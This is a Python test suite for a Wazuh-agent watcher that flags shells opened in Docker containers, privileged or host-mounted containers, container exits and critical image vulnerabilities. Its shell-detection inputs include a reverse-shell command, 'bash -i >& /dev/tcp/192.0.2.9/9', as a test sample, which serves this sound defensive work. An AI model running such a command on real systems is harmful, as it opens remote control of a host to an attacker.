# covers: roles/sys-svc-wazuh-agent/files/python/watch.py roles/sys-svc-wazuh-agent/files/python/relay.py roles/sys-svc-wazuh-agent/meta/services.yml
from __future__ import annotations

import json
import time
import unittest
import unittest.mock
from pathlib import Path
from typing import TYPE_CHECKING

from tests.utils.wazuh.relay import PROXY
from tests.utils.wazuh.watch import (
    APPLICATION,
    DECLARED,
    IMAGE,
    LABEL,
    SCANNER,
    WatchCase,
    watch,
)

if TYPE_CHECKING:
    from collections.abc import Iterator

HEALTH = "curl -fsS http://127.0.0.1/ | grep ok"


class TestAShell(WatchCase, unittest.TestCase):
    def test_a_shell_that_waits_for_commands_is_told(self) -> None:
        for command in (
            "sh ",
            "/bin/bash ",
            "bash -l",
            "sh -c exec bash",
            "/usr/bin/env -i sh -c 'x'; ash",
            "busybox sh",
            "env TERM=xterm bash",
            "/usr/bin/env -i PATH=/bin bash -l",
            "su - www-data",
            "su",
            "su-exec www-data ash",
            "timeout 60 /bin/sh -i",
            "bash --norc",
            "bash -",
            "sh -c 'bash -'",
            "bash --rcfile /tmp/x -i",
            "bash -o vi",
            "sh -c bash -i >& /dev/tcp/192.0.2.9/9 0>&1",
            "sh -c 'bash -i'",
            "sh -s",
            "sh -s -- a b",
            "/bin/bash -es /tmp/x",
        ):
            with self.subTest(command=command):
                (found,) = self.take(f"exec_start: {command}")
                self.assertEqual(
                    (APPLICATION, "container-shell", "pixelfed", IMAGE),
                    tuple(
                        found[key]
                        for key in ("application", "event", "instance", "image")
                    ),
                )

    def test_a_command_is_no_shell(self) -> None:
        for command in (
            f"/bin/sh -c {HEALTH}",
            "sh -ec php artisan migrate --force",
            "bash /opt/backup.sh",
            "php artisan tinker",
            "cat /etc/bash.bashrc",
            "pg_isready -U postgres",
            "su -s /bin/sh www-data -c php occ status",
            "su-exec www-data php occ status",
            "env bash /opt/backup.sh",
            "bash -o pipefail -c pg_dumpall",
            "ls /bin/sh",
            "bash - /opt/backup.sh",
            f"sh -c {'x' * 2036}; bash /opt/backup.sh",
        ):
            with self.subTest(command=command):
                self.assertEqual([], self.take(f"exec_start: {command}"))

    def test_no_command_holds_the_service_up(self) -> None:
        for words in (
            " -s" * 5000,
            " -o" * 5000,
            " --rcfile" * 5000,
            " -c env sh -s" * 5000,
            " -c env" * 200 + " sh -" + "s" * 630,
        ):
            with self.subTest(words=words[:20]):
                started = time.process_time()
                self.take(f"exec_start: sh{words} (")
                self.assertLess(time.process_time() - started, 3)

    def test_the_health_check_of_an_image_is_no_shell(self) -> None:
        self.host.container = {
            "Config": {"Healthcheck": {"Test": ["CMD-SHELL", "ok=1 && sh"]}}
        }
        self.assertEqual([], self.take("exec_start: /bin/sh -c ok=1 && sh"))
        self.assertEqual(1, len(self.take("exec_start: sh")))

    def test_a_deploy_may_open_a_shell(self) -> None:
        for command, given in (
            (b"python3\0/root/AnsiballZ_command.py\0", "/dev/null"),
            (b"/usr/bin/python3.13\0", "pipe:[7]"),
            (b"python3\0", "socket:[7]"),
        ):
            with self.subTest(command=command, given=given):
                process = self.process(command, given)
                with self.owned(0):
                    self.assertEqual([], self.take("exec_start: bash"))
                with self.owned(1000):
                    self.assertEqual(1, len(self.take("exec_start: bash")))
                self.link(process / "ns/pid", "pid:[2]")
                with self.owned(0):
                    self.assertEqual(1, len(self.take("exec_start: bash")))

    def test_another_python_is_no_deploy(self) -> None:
        for command, given in (
            (b"python3\0/usr/bin/tool\0", "pipe:[7]"),
            (b"python3\0", "/dev/pts/0"),
            (b"/usr/bin/pythonista\0", "pipe:[7]"),
        ):
            with self.subTest(command=command, given=given), self.owned(0):
                self.process(command, given)
                self.assertEqual(1, len(self.take("exec_start: bash")))

    def test_a_deploy_goes_on_between_two_steps(self) -> None:
        process = self.process(b"python3\0", "pipe:[7]")
        watcher, clock = self.watcher(), [100.0]
        with unittest.mock.patch.object(watch, "monotonic", lambda: clock[0]):
            with self.owned(0):
                self.assertTrue(watcher.deploy_runs())
            (process / "cmdline").unlink()
            clock[0] += self.settings["pause"] / 2
            self.assertTrue(watcher.deploy_runs())
            clock[0] += self.settings["pause"]
            self.assertFalse(watcher.deploy_runs())

    def test_prometheus_learns_when_a_deploy_was_seen(self) -> None:
        metric = self.folder / "metrics/deploy.prom"
        metric.parent.mkdir()
        self.watcher().mark_deploy()
        self.assertFalse(metric.exists())
        self.process(b"python3\0", "pipe:[7]")
        before = time.time()
        with self.owned(0):
            self.watcher().mark_deploy()
        with metric.open(encoding="utf-8") as held:
            name, value = held.read().splitlines()[-1].split()
        self.assertTrue(name.startswith("infinito_deploy_seen_timestamp_seconds"))
        self.assertGreaterEqual(float(value), int(before))
        self.assertEqual([metric], list(metric.parent.iterdir()))

    def test_a_step_between_two_looks_at_the_scan_is_seen(self) -> None:
        metric = Path(self.settings["metric"])
        metric.parent.mkdir()
        self.settings["pause"] = DECLARED["pause_seconds"]
        watcher, clock = self.watcher(), [1000.0]
        half = self.settings["pause"] / 2

        def stream() -> Iterator[list[dict]]:
            yield []
            process = self.process(b"python3\0", "pipe:[7]")
            clock[0] += half
            yield []
            (process / "cmdline").unlink()
            self.assertFalse(metric.exists())
            clock[0] += half
            yield []

        with (
            unittest.mock.patch.object(watch, "monotonic", lambda: clock[0]),
            unittest.mock.patch.object(watcher, "stream", stream),
            self.owned(0),
        ):
            watcher.follow()
        self.assertTrue(metric.exists())

    @staticmethod
    def owned(owner: int) -> object:
        real = Path.stat

        def stat(path: Path, **more: bool) -> object:
            if path.name == "cmdline":
                return unittest.mock.Mock(st_uid=owner)
            return real(path, **more)

        return unittest.mock.patch.object(Path, "stat", stat)

    @staticmethod
    def link(path: Path, target: str) -> None:
        path.parent.mkdir(parents=True, exist_ok=True)
        path.unlink(missing_ok=True)
        path.symlink_to(target)

    def process(self, command: bytes, given: str) -> Path:
        """
        Args:
            command: its command line.
            given: what its standard input is.

        Returns:
            The folder of a process of this host.
        """
        process = self.folder / "proc/4711"
        for one in (process, self.folder / "proc/1"):
            self.link(one / "ns/pid", "pid:[1]")
        self.link(process / "fd/0", given)
        (process / "cmdline").write_bytes(command)
        return process


class TestTheLifeOfAContainer(WatchCase, unittest.TestCase):
    def test_a_container_without_memory_is_told(self) -> None:
        (found,) = self.take("oom")
        self.assertEqual("container-memory", found["event"])

    def test_an_end_counts_unless_a_job_is_done(self) -> None:
        swarm = {"com__docker__swarm__service__name": "pixelfed_web"}
        for policy, code, labels, told in (
            ("no", "0", {}, []),
            ("no", "1", {}, ["pixelfed"]),
            ("unless-stopped", "0", {}, ["pixelfed"]),
            ("no", "0", swarm, ["pixelfed_web"]),
        ):
            with self.subTest(policy=policy, code=code, labels=labels):
                self.host.container = {
                    "HostConfig": {"RestartPolicy": {"Name": policy}}
                }
                found = self.take("die", exitCode=code, **labels)
                self.assertEqual(told, [one["instance"] for one in found])
                self.assertLessEqual(
                    {one["event"] for one in found}, {"container-exit"}
                )


class TestAContainerWithPowers(WatchCase, unittest.TestCase):
    powers = (
        {"HostConfig": {"Privileged": True}},
        {"HostConfig": {"NetworkMode": "host"}},
        {"Mounts": [{"Source": "/var/run/docker.sock"}]},
        {"Mounts": [{"Source": "/var/run"}]},
        {"Mounts": [{"Source": "/"}]},
        {"HostConfig": {"PidMode": "host"}},
        {"HostConfig": {"CapAdd": ["SYS_ADMIN"]}},
        {"HostConfig": {"CapAdd": ["CAP_SYS_ADMIN"]}},
        {"HostConfig": {"CapAdd": ["ALL"]}},
    )

    def test_a_power_nobody_declared_is_told(self) -> None:
        for container in self.powers:
            with self.subTest(container=container):
                self.host.container = container
                (found,) = self.take("create")
                self.assertEqual(
                    ("container-power", APPLICATION),
                    (found["event"], found["application"]),
                )

    def test_a_label_of_any_length_hides_no_power(self) -> None:
        self.host.container = self.powers[0]
        service = {"com__docker__compose__service": "x" * 70000}
        (found,) = self.take("create", **service)
        self.assertEqual("container-power", found["event"])
        (power,) = self.watcher().powers("c1")
        self.assertIn(power, found["text"])

    def test_a_damaged_state_does_not_stop_the_watcher(self) -> None:
        self.host.container = self.powers[0]
        Path(self.settings["state"]).write_text("", encoding="utf-8")
        self.assertEqual(1, len(self.take("create")))

    def test_an_engine_that_fails_once_hides_no_power(self) -> None:
        self.host.container = self.powers[0]
        self.host.silent = ["inspect"]
        self.assertEqual(1, len(self.take("create")))
        self.host.silent = ["inspect"] * 9
        self.assertEqual([], self.take("create"))

    def test_a_report_the_journal_refuses_is_no_report(self) -> None:
        self.host.container = self.powers[0]
        self.host.silent = ["logger"]
        with self.assertRaises(SystemExit):
            self.take("create")

    def test_a_declared_power_is_no_news_but_another_one_is(self) -> None:
        labels = {LABEL.replace(".", "__"): PROXY}
        self.host.container = self.powers[1]
        self.assertEqual([], self.take("create", **labels))
        self.host.container = self.powers[0]
        self.assertEqual(1, len(self.take("create", **labels)))

    def test_an_ordinary_container_is_no_news(self) -> None:
        self.host.container = {
            "HostConfig": {
                "Privileged": False,
                "NetworkMode": "pixelfed_default",
                "PidMode": "",
                "CapAdd": ["CAP_NET_ADMIN"],
            },
            "Mounts": [{"Source": "/var/lib/docker/volumes/data"}, {"Source": ""}],
        }
        self.assertEqual([], self.take("create"))

    def test_a_container_without_a_name_is_judged_by_its_image(self) -> None:
        nameless = {LABEL.replace(".", "__"): ""}
        self.host.container = self.powers[2]
        self.assertEqual([], self.take("create", image=f"{SCANNER}:0.7", **nameless))
        (found,) = self.take("create", image="example.org/trivy:0.7", **nameless)
        self.assertEqual(DECLARED["unnamed"], found["application"])


class TestTheScanOfTheImages(WatchCase, unittest.TestCase):
    def setUp(self) -> None:
        super().setUp()
        self.host.listing = [f"\tpixelfed\t{APPLICATION}", "stack\t\tweb-app-matomo"]
        self.finding = {
            "target": "pixelfed/web",
            "kind": "container",
            "image": IMAGE,
            "id": "CVE-2026-1",
            "severity": "CRITICAL",
            "package": "zlib",
            "installed_version": "1.3",
            "fixed_version": "1.4",
            "suppressed": False,
        }
        self.scans = 0

    def scan(
        self, *findings: dict, errors: tuple = (), unfixed: tuple = ()
    ) -> list[dict]:
        """
        Args:
            findings: what the next scan of the images finds.
            errors: the scanners that did not deliver.
            unfixed: what it finds that nobody has repaired yet.

        Returns:
            What Wazuh gets to know about it.
        """
        path = Path(self.settings["report"])
        beside = path.with_suffix(".new")
        report = {"findings": findings, "unfixed": unfixed, "errors": errors}
        beside.write_text(json.dumps(report))
        beside.replace(path)
        self.scans += 1
        watch.os.utime(path, (self.scans, self.scans))
        watcher = self.watcher()
        watcher.scan()
        watcher.keep()
        return self.told()

    def test_a_critical_vulnerability_is_told_once_until_it_comes_back(self) -> None:
        (found,) = self.scan(self.finding, self.finding)
        self.assertEqual(
            (
                "critical-vulnerability",
                APPLICATION,
                "example.org/pixelfed:1",
                "CVE-2026-1",
            ),
            tuple(
                found[key] for key in ("event", "application", "image", "vulnerability")
            ),
        )
        self.assertIn("repaired in 1.4", found["text"])
        self.assertEqual([], self.scan(self.finding))
        self.assertEqual([], self.scan())
        self.assertEqual(1, len(self.scan(self.finding)))

    def test_a_scan_is_read_again_when_the_engine_does_not_answer(self) -> None:
        self.host.silent = ["ps"]
        self.assertEqual([], self.scan(self.finding))
        watcher = self.watcher()
        watcher.scan()
        self.assertEqual(1, len(self.told()))

    def test_a_scan_that_failed_in_part_forgets_nothing(self) -> None:
        other = {**self.finding, "id": "CVE-2026-2"}
        self.assertEqual(1, len(self.scan(self.finding)))
        (found,) = self.scan(other, errors=("grype: no database",))
        self.assertEqual("CVE-2026-2", found["vulnerability"])
        self.assertEqual([], self.scan(self.finding, other))

    def test_a_vulnerability_nobody_has_repaired_yet_is_told_too(self) -> None:
        (found,) = self.scan(unfixed=({**self.finding, "fixed_version": None},))
        self.assertEqual("critical-vulnerability", found["event"])
        self.assertIn("not repaired yet", found["text"])

    def test_two_applications_with_one_image_are_both_named(self) -> None:
        found = self.scan(self.finding, {**self.finding, "target": "stack/matomo"})
        self.assertEqual(
            {APPLICATION, "web-app-matomo"}, {one["application"] for one in found}
        )

    def test_what_nobody_has_to_repair_is_no_news(self) -> None:
        for change in (
            {"severity": "HIGH"},
            {"suppressed": True},
            {"kind": "host"},
            {"target": "stranger/web"},
        ):
            with self.subTest(change=change):
                self.assertEqual([], self.scan({**self.finding, **change}))


if __name__ == "__main__":
    unittest.main()
